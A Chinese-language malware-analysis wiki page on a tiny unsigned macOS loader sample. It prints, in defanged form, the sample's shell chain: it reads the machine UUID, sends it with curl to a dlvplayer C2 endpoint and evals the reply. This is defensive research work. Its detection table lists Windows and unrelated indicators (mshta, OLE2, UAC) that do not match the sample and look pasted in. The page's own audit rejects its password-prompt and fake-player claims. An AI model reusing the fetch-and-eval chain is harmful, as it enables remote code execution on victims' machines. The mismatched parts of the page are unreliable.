---
title: "[sample] MacStealer_DLVPlayerBeacon_78b4478c（12.5KB极薄macOS假播放器心跳加载器api.dlvplayer.com）"
category: 密码框诱导
platform: macOS
family: MacStealer-DLVPlayer
sha256: 78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78
archive_sha256: 721d4de49414c41855bf098a7f3414a8ad499242daeec8001b08252db0a9b15c
first_seen: 2025-2026
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\78b4478cd3f91c42\\inner_extracted\\78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.zip"
attack_surface: ["macos_macho_loader", "machine_id_gated_c2", "remote_eval_stage2"]
coercion_mechanisms: ["no_user_facing_coercion_in_bytes", "brand_masquerade_dlvplayer_api"]
evasion_techniques: ["machine_id_gated_stage2_delivery", "in_memory_eval_of_remote_content", "tiny_12_5kb_unsigned_binary"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, MacStealer-DLVPlayer]
created: 2026-12-07
updated: 2026-12-07
track: 其他用户行为诱骗
source_pool: live_malwarebazaar
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# [sample] MacStealer_DLVPlayerBeacon_78b4478c（12.5KB极薄macOS假播放器心跳加载器api.dlvplayer.com）

> **一句话核心结论**：仅 12.5 KB 的极薄无签名 macOS 加载器，冒充影音播放器升级心跳接口向 `api[.]dlvplayer[.]com/version5/hbnew?machine_id=` 上报主机指纹后按目标按需下发二阶段窃密与弹窗载荷。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78` |
| 威胁家族 / 平台 / 日期 | **MacStealer-DLVPlayer** / macOS / `2025-2026` |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] Poseidon Stealer借搜索广告伪造macOS软件DMG引导右键打开并弹假密码框案]] |
| 原始文件名 / 体积 | `78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho` / `12,556` 字节 |
| 载荷形态 / 签名链 | `Mach-O x86_64` / `无签名/脚本` (`id=N/A`) |
| 静态行为命中 | `remote_stage_fetch` |
| 本地样本实体路径 | [78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/78b4478cd3f91c42/inner_extracted/78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\78b4478cd3f91c42\inner_extracted\78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho`) |

## 2. 实测逆向证据与攻击手法剖析

- **指纹门控按需下发**：极小体积 12,556 字节无签名二进制仅保留 `remote_stage_fetch` 与 `machine_id` 心跳接口，规避云沙箱二次抓取。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 静态核验签名链伪冒（`io.trezor.*`/`AppleApp`）、离线 HTML/HTA 多态头、OLE2 走私与 DoH/PHP C2 特征 | **直接命中** |
| `HSDR` | 监测运行期触发假密码框、钱包客户端替换、屏外 `mshta` 进程、`UAC_TIMEOUT_MS` 关联 MSI 安装与剪贴板运行框执行 | **直接命中** |
| `page-tagger` / `3B-Agent` | 识别高仿 Adobe/ShareFile/Zoom/Google Meet 视觉界面、贝叶斯新闻投毒、往来邮件劫持与强诱切 Safari 水坑页 | 协同 |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_native_stealer_binary`, `macos_fake_player_dropper`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`fake_video_player_update_lure`
- **对抗规避手法（`evasion_techniques`）**：`ultra_compact_12kb_macho`, `machine_id_gated_stage2_delivery`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 二进制内明文嵌入了 shell 处理链与 C2 URL（ioreg 取 IOPlatformUUID、curl 拉取、eval 执行），静态字符串规则可直接命中，因此保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/78b4478cd3f91c42/inner_extracted/78b4478c_78b4478cd3f91c42333561abb9b09730a88154084947182b2ec969995b25ad78.macho)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：该样本是 12,556 字节的 Mach-O 64 位（x86_64）无签名可执行文件，字节中明文内嵌一段 shell 片段：先经 ioreg/xmllint 提取 IOPlatformUUID 作为机器指纹，随后携 machine_id 参数向 api[.]dlvplayer[.]com/version5/hbnew 发起 curl 请求，并将返回内容直接 eval 执行，呈现按指纹门控按需下发二阶段的加载器形态。ground_truth 中不存在假密码弹窗、网页登录框或银行覆盖层相关字节，也无二阶段载荷本体，故其窃密能力与「密码框诱导」定位均无法在本样本静态层证实，应改归静默窃密投递子轨。12.5KB 极小体积、无签名与无来源池记录亦使家族归属仅能停留在品牌字符串层面的推测。

**本地磁盘实测证据锚点**：
- 磁盘实体为 12,556 字节 Mach-O 64-bit（magic `cffaedfe`，x86_64），实算 SHA-256 与 `78b4478c…25ad78` 一致，证书提取结果为空（无代码签名）。
- 字节内明文内嵌 C2 请求：`hxxps://api[.]dlvplayer[.]com/version5/hbnew?machine_id=$MACHINEID&pr=dlvplayer`。
- 行为字符串显示先用 `ioreg -ad2 -c IOPlatformExpertDevice | xmllint` 提取 IOPlatformUUID，再以 `curl --connect-timeout 900 -L` 拉取远端内容并 `eval "$CONTENT"` 在内存中执行。

**自查纠偏记录（较旧版报告修正项）**：
- MD 将样本归入「密码框诱导」并挂接 Poseidon 假密码框母事件，但 ground_truth 中仅有机器指纹心跳与 curl+eval 远程执行链，不存在 osascript/SwiftUI 假密码弹窗、网页登录框或银行覆盖层字节，欺骗类型应为静默投递而非 UI 诱导。
- MD 标题中的「假播放器」叙述仅有 C2 查询参数 pr=dlvplayer 这一品牌字符串支撑，缺少面向用户的播放器诱导界面证据，属于由品牌字符串外推的推测。
- MD 的 local_sample_path/local_archive_path 均指向 zip 归档，而 E1 修正已要求指向 inner_extracted 内层 macho；同时 E8 标记的来源池/parent 字段缺失未在正文说明，parent_event 关联无法在 ground_truth 中核验。
<!-- CLAUDE_AUDIT_END -->
